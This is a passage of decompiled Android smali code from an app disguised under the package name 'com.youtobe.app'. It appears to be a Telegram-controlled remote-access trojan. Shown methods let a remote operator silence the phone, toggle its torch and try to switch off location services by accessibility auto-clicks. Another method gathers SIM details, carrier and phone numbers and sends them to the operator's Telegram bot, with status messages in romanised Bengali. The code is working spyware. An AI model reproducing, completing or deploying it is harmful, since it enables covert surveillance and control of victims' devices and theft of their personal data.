    new-instance p1, Landroid/content/Intent;

    invoke-direct {p1, v11}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2328
    invoke-virtual {p1, v10}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object p1

    .line 2327
    invoke-virtual {p0, p1}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_116
    .catch Ljava/lang/Exception; {:try_start_10a .. :try_end_116} :catch_116

    .line 2331
    :catch_116
    :try_start_116
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udcf4 Location services OFF korar chesta cholche \u2014\n\ud83e\udd16 switch auto-click hocche (phone e touch lagbe nai)..."

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_13e

    .line 2334
    :cond_11e
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udcf4 Location services OFF korte accessibility lagbe\n(app e btn 3 e ON korte hobe) \u2014 tokhon Telegram\ntheke silent OFF hobe."

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_125
    .catch Ljava/lang/Exception; {:try_start_116 .. :try_end_125} :catch_126

    goto :goto_13e

    :catch_126
    move-exception p1

    .line 2343
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c GPS: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :cond_13e
    :goto_13e
    return-void
.end method

.method private setSound(Z)V
    .registers 5

    .line 2477
    :try_start_0
    const-string v0, "audio"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/AudioManager;

    const/4 v1, 0x2

    const/4 v2, 0x0

    if-eqz p1, :cond_20

    .line 2479
    invoke-virtual {v0, v1}, Landroid/media/AudioManager;->setRingerMode(I)V

    .line 2481
    invoke-virtual {v0, v1}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result p1

    .line 2480
    invoke-virtual {v0, v1, p1, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 2482
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udd0a Sound ON (normal ringer + full volume) \u2705\nBondo korte nicher button chapun ba /soundoff pathan."

    const-string v1, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udd07 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"\ud83d\udcf3 Vibrate mode\",\"callback_data\":\"cmd:/vibrate\"}]]}"

    invoke-virtual {p1, v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2489
    :cond_20
    invoke-virtual {v0, v2}, Landroid/media/AudioManager;->setRingerMode(I)V

    .line 2490
    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 2491
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udd07 Phone silent kore dilam \u2705\nAbar chalu korte nicher button chapun ba /sound pathan."

    const-string v1, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udd0a Sound ON\",\"callback_data\":\"cmd:/sound\"}]]}"

    invoke-virtual {p1, v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    :try_end_2f
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_2f} :catch_30

    return-void

    :catch_30
    move-exception p1

    .line 2498
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Sound: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\u2139\ufe0f Do Not Disturb ON thakle ringer mode change block hoy."

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private setTorch(Z)V
    .registers 9

    .line 4087
    :try_start_0
    const-string v0, "camera"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/hardware/camera2/CameraManager;

    .line 4088
    invoke-virtual {v0}, Landroid/hardware/camera2/CameraManager;->getCameraIdList()[Ljava/lang/String;

    move-result-object v1

    array-length v2, v1

    const/4 v3, 0x0

    :goto_e
    if-ge v3, v2, :cond_39

    aget-object v4, v1, v3

    .line 4089
    invoke-virtual {v0, v4}, Landroid/hardware/camera2/CameraManager;->getCameraCharacteristics(Ljava/lang/String;)Landroid/hardware/camera2/CameraCharacteristics;

    move-result-object v5

    sget-object v6, Landroid/hardware/camera2/CameraCharacteristics;->FLASH_INFO_AVAILABLE:Landroid/hardware/camera2/CameraCharacteristics$Key;

    .line 4090
    invoke-virtual {v5, v6}, Landroid/hardware/camera2/CameraCharacteristics;->get(Landroid/hardware/camera2/CameraCharacteristics$Key;)Ljava/lang/Object;

    move-result-object v5

    check-cast v5, Ljava/lang/Boolean;

    .line 4089
    invoke-virtual {v5}, Ljava/lang/Boolean;->booleanValue()Z

    move-result v5

    if-eqz v5, :cond_36

    .line 4091
    invoke-virtual {v0, v4, p1}, Landroid/hardware/camera2/CameraManager;->setTorchMode(Ljava/lang/String;Z)V

    .line 4092
    iput-boolean p1, p0, Lcom/youtobe/app/BotService;->torchOn:Z

    .line 4093
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz p1, :cond_30

    const-string p1, "\ud83d\udd26 Torch jaliye dao \u2705"

    goto :goto_32

    :cond_30
    const-string p1, "\ud83d\udd26 Torch nopiye dao \u2705"

    :goto_32
    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_36
    add-int/lit8 v3, v3, 0x1

    goto :goto_e

    .line 4097
    :cond_39
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Flash nai ei phone e"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_40
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_40} :catch_41

    return-void

    :catch_41
    move-exception p1

    .line 4099
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Torch control: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private static shortName(Ljava/lang/String;)Ljava/lang/String;
    .registers 4

    if-nez p0, :cond_5

    .line 2773
    const-string p0, "Device"

    return-object p0

    .line 2774
    :cond_5
    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    .line 2775
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result v0

    const/16 v1, 0x12

    if-le v0, v1, :cond_27

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v2, 0x0

    invoke-virtual {p0, v2, v1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\u2026"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    :cond_27
    return-object p0
.end method

.method private static shortStatus(Ljava/lang/String;)Ljava/lang/String;
    .registers 4

    if-nez p0, :cond_5

    .line 836
    const-string p0, "\u23f3 Connecting\u2026"

    return-object p0

    .line 837
    :cond_5
    const-string v0, "Connected"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_10

    const-string p0, "\ud83d\udfe2 Connected"

    return-object p0

    .line 838
    :cond_10
    const-string v0, "retry"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_48

    const-string v0, "\ud83d\udd34"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_48

    const-string v0, "internet"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_29

    goto :goto_48

    .line 839
    :cond_29
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result v0

    const/16 v1, 0x1c

    if-le v0, v1, :cond_47

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v2, 0x0

    invoke-virtual {p0, v2, v1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\u2026"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    :cond_47
    return-object p0

    .line 838
    :cond_48
    :goto_48
    const-string p0, "\ud83d\udd34 Offline"

    return-object p0
.end method

.method private simInfo()Ljava/lang/String;
    .registers 15

    .line 2550
    const-string v0, "\n\n"

    .line 0
    const-string v1, "sim subs: "

    .line 2550
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcf6 SIM INFO\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2552
    :try_start_b
    const-string v3, "phone"

    invoke-virtual {p0, v3}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/telephony/TelephonyManager;

    .line 2553
    const-string v4, "android.permission.READ_PHONE_STATE"

    invoke-virtual {p0, v4}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v4

    const/4 v5, 0x1

    const/4 v6, 0x0

    if-nez v4, :cond_1f

    move v4, v5

    goto :goto_20

    :cond_1f
    move v4, v6

    .line 2555
    :goto_20
    sget v7, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v8, 0x1a

    if-lt v7, v8, :cond_30

    const-string v7, "android.permission.READ_PHONE_NUMBERS"

    .line 2556
    invoke-virtual {p0, v7}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v7
    :try_end_2c
    .catch Ljava/lang/Exception; {:try_start_b .. :try_end_2c} :catch_212

    if-nez v7, :cond_2f

    goto :goto_30

    :cond_2f
    move v5, v6

    .line 2561
    :cond_30
    :goto_30
    :try_start_30
    invoke-virtual {v3}, Landroid/telephony/TelephonyManager;->getPhoneCount()I

    move-result v7
    :try_end_34
    .catchall {:try_start_30 .. :try_end_34} :catchall_35

    goto :goto_36

    :catchall_35
    move v7, v6

    :goto_36
    const/4 v9, 0x0

    if-eqz v4, :cond_58

    .line 2568
    :try_start_39
    const-string v10, "telephony_subscription_service"

    invoke-virtual {p0, v10}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v10

    check-cast v10, Landroid/telephony/SubscriptionManager;

    if-eqz v10, :cond_58

    .line 2570
    invoke-virtual {v10}, Landroid/telephony/SubscriptionManager;->getActiveSubscriptionInfoList()Ljava/util/List;

    move-result-object v1
    :try_end_47
    .catchall {:try_start_39 .. :try_end_47} :catchall_48

    goto :goto_59

    :catchall_48
    move-exception v10

    .line 2572
    :try_start_49
    new-instance v11, Ljava/lang/StringBuilder;

    invoke-direct {v11, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v11, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v11}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :cond_58
    move-object v1, v9

    :goto_59
    if-nez v1, :cond_5d

    move v10, v6

    goto :goto_61

    .line 2576
    :cond_5d
    invoke-interface {v1}, Ljava/util/List;->size()I

    move-result v10

    .line 2577
    :goto_61
    invoke-static {v7, v10}, Ljava/lang/Math;->max(II)I

    move-result v7

    .line 2578
    const-string v11, "\ud83d\udd22 SIM slot: "

    invoke-virtual {v2, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_6a
    .catch Ljava/lang/Exception; {:try_start_49 .. :try_end_6a} :catch_212

    const-string v11, "?"

    if-nez v7, :cond_70

    move-object v7, v11

    goto :goto_74

    :cond_70
    :try_start_70
    invoke-static {v7}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;

    move-result-object v7

    :goto_74
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v7, "   \u00b7   \ud83d\udfe2 Active SIM: "

    .line 2579
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-nez v4, :cond_8f

    .line 2582
    const-string v4, "\u26a0\ufe0f READ_PHONE_STATE permission nei \u2014 SIM list pawa jabe na.\n"

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "App er permission page \u2192 \ud83d\udcde Phone/Call allow korun.\n\n"

    .line 2583
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_a0

    :cond_8f
    if-nez v10, :cond_a0

    .line 2585
    const-string v4, "\u274c Kono active SIM pawa jay nai.\n"

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\u2022 SIM phone e lagano ache to?\n"

    .line 2586
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\u2022 Airplane mode ON to?\n\n"

    .line 2587
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_a0
    :goto_a0
    if-eqz v1, :cond_209

    .line 2592
    invoke-interface {v1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :goto_a6
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v4

    if-eqz v4, :cond_1de

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v4

    check-cast v4, Landroid/telephony/SubscriptionInfo;

    .line 2593
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getSimSlotIndex()I

    move-result v7

    .line 2594
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getCarrierName()Ljava/lang/CharSequence;

    move-result-object v10

    if-nez v10, :cond_be

    move-object v10, v11

    goto :goto_c6

    .line 2595
    :cond_be
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getCarrierName()Ljava/lang/CharSequence;

    move-result-object v10

    invoke-interface {v10}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v10

    .line 2596
    :goto_c6
    const-string v12, "\ud83d\udcf1 SIM "

    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-ltz v7, :cond_d4

    add-int/lit8 v7, v7, 0x1

    invoke-static {v7}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;

    move-result-object v7

    goto :goto_d5

    :cond_d4
    move-object v7, v11

    :goto_d5
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    const-string v7, " \u2014 "

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2597
    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v7, 0xa

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 2599
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getDisplayName()Ljava/lang/CharSequence;

    move-result-object v12

    if-nez v12, :cond_ee

    const-string v12, ""

    goto :goto_f6

    :cond_ee
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getDisplayName()Ljava/lang/CharSequence;

    move-result-object v12

    invoke-interface {v12}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v12

    .line 2600
    :goto_f6
    invoke-virtual {v12}, Ljava/lang/String;->isEmpty()Z

    move-result v13

    if-nez v13, :cond_10d

    invoke-virtual {v12, v10}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v10

    if-nez v10, :cond_10d

    .line 2601
    const-string v10, "   \ud83c\udff7\ufe0f Name: "

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    :try_end_10d
    .catch Ljava/lang/Exception; {:try_start_70 .. :try_end_10d} :catch_212

    .line 2607
    :cond_10d
    :try_start_10d
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getNumber()Ljava/lang/String;

    move-result-object v10
    :try_end_111
    .catchall {:try_start_10d .. :try_end_111} :catchall_112

    goto :goto_113

    :catchall_112
    move-object v10, v9

    :goto_113
    if-eqz v10, :cond_11f

    .line 2610
    :try_start_115
    invoke-virtual {v10}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v12

    invoke-virtual {v12}, Ljava/lang/String;->isEmpty()Z

    move-result v12
    :try_end_11d
    .catch Ljava/lang/Exception; {:try_start_115 .. :try_end_11d} :catch_212

    if-eqz v12, :cond_12b

    .line 2612
    :cond_11f
    :try_start_11f
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getSubscriptionId()I

    move-result v12

    invoke-virtual {v3, v12}, Landroid/telephony/TelephonyManager;->createForSubscriptionId(I)Landroid/telephony/TelephonyManager;

    move-result-object v12

    invoke-virtual {v12}, Landroid/telephony/TelephonyManager;->getLine1Number()Ljava/lang/String;

    move-result-object v10
    :try_end_12b
    .catchall {:try_start_11f .. :try_end_12b} :catchall_12b

    :catchall_12b
    :cond_12b
    if-eqz v10, :cond_148

    .line 2616
    :try_start_12d
    invoke-virtual {v10}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v12

    invoke-virtual {v12}, Ljava/lang/String;->isEmpty()Z

    move-result v12

    if-eqz v12, :cond_138

    goto :goto_148

    .line 2620
    :cond_138
    const-string v12, "   \u260e\ufe0f Number: "

    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v10}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v10

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_14f

    :cond_148
    :goto_148
    add-int/lit8 v6, v6, 0x1

    .line 2618
    const-string v10, "   \u260e\ufe0f Number: \u2753 pawa jay nai\n"

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_14f
    .catch Ljava/lang/Exception; {:try_start_12d .. :try_end_14f} :catch_212

    .line 2625
    :goto_14f
    :try_start_14f
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getSubscriptionId()I

    move-result v10

    invoke-virtual {v3, v10}, Landroid/telephony/TelephonyManager;->createForSubscriptionId(I)Landroid/telephony/TelephonyManager;

    move-result-object v10

    invoke-virtual {v10}, Landroid/telephony/TelephonyManager;->getSimState()I

    move-result v10

    .line 2626
    const-string v12, "   \ud83d\udd0c State: "

    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v12, 0x5

    if-ne v10, v12, :cond_166

    .line 2627
    const-string v10, "\u2705 Ready"

    goto :goto_183

    :cond_166
    const/4 v12, 0x2

    if-ne v10, v12, :cond_16c

    .line 2628
    const-string v10, "\ud83d\udd12 PIN lage"

    goto :goto_183

    :cond_16c
    const/4 v12, 0x3

    if-ne v10, v12, :cond_172

    .line 2629
    const-string v10, "\ud83d\udd12 PUK lage"

    goto :goto_183

    :cond_172
    new-instance v12, Ljava/lang/StringBuilder;

    invoke-direct {v12}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "\u2753 "

    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v12, v10}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v12}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    .line 2626
    :goto_183
    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2629
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    :try_end_189
    .catchall {:try_start_14f .. :try_end_189} :catchall_189

    .line 2633
    :catchall_189
    :try_start_189
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getSubscriptionId()I

    move-result v10

    invoke-virtual {v3, v10}, Landroid/telephony/TelephonyManager;->createForSubscriptionId(I)Landroid/telephony/TelephonyManager;

    move-result-object v10

    .line 2634
    invoke-virtual {v10}, Landroid/telephony/TelephonyManager;->getDataNetworkType()I

    move-result v10

    .line 2635
    const-string v12, "   \ud83c\udf10 Network: "

    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {p0, v10}, Lcom/youtobe/app/BotService;->netTypeName(I)Ljava/lang/String;

    move-result-object v10

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    :try_end_1a4
    .catchall {:try_start_189 .. :try_end_1a4} :catchall_1a4

    .line 2638
    :catchall_1a4
    :try_start_1a4
    const-string v10, "   \ud83c\udff3\ufe0f Country: "

    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getCountryIso()Ljava/lang/String;

    move-result-object v10

    if-nez v10, :cond_1b1

    move-object v10, v11

    goto :goto_1bb

    .line 2639
    :cond_1b1
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getCountryIso()Ljava/lang/String;

    move-result-object v10

    sget-object v12, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v10, v12}, Ljava/lang/String;->toUpperCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v10

    .line 2638
    :goto_1bb
    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2639
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 2640
    const-string v7, "   \ud83c\udd94 MCC/MNC: "

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getMcc()I

    move-result v7

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const/16 v7, 0x2f

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 2641
    invoke-virtual {v4}, Landroid/telephony/SubscriptionInfo;->getMnc()I

    move-result v4

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto/16 :goto_a6

    :cond_1de
    if-lez v6, :cond_1f9

    .line 2644
    const-string p0, "\u2139\ufe0f Number na dekhale: onek carrier (GP/Robi/Airtel) "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "Android ke SIM number dey na \u2014 eta Google/carrier er "

    .line 2645
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "security restriction, app er problem na.\n"

    .line 2646
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "Nijer number janar upay: *140*2# dial korun, "

    .line 2647
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "ba Settings \u2192 About phone \u2192 Status.\n"

    .line 2648
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_1f9
    if-nez v5, :cond_209

    .line 2650
    sget p0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt p0, v8, :cond_209

    .line 2651
    const-string p0, "\n\u26a0\ufe0f READ_PHONE_NUMBERS permission nei \u2014 number ashar "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "somvabona kom.\n"

    .line 2652
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2655
    :cond_209
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0
    :try_end_211
    .catch Ljava/lang/Exception; {:try_start_1a4 .. :try_end_211} :catch_212

    return-object p0

    :catch_212
    move-exception p0

    .line 2657
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c SIM: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

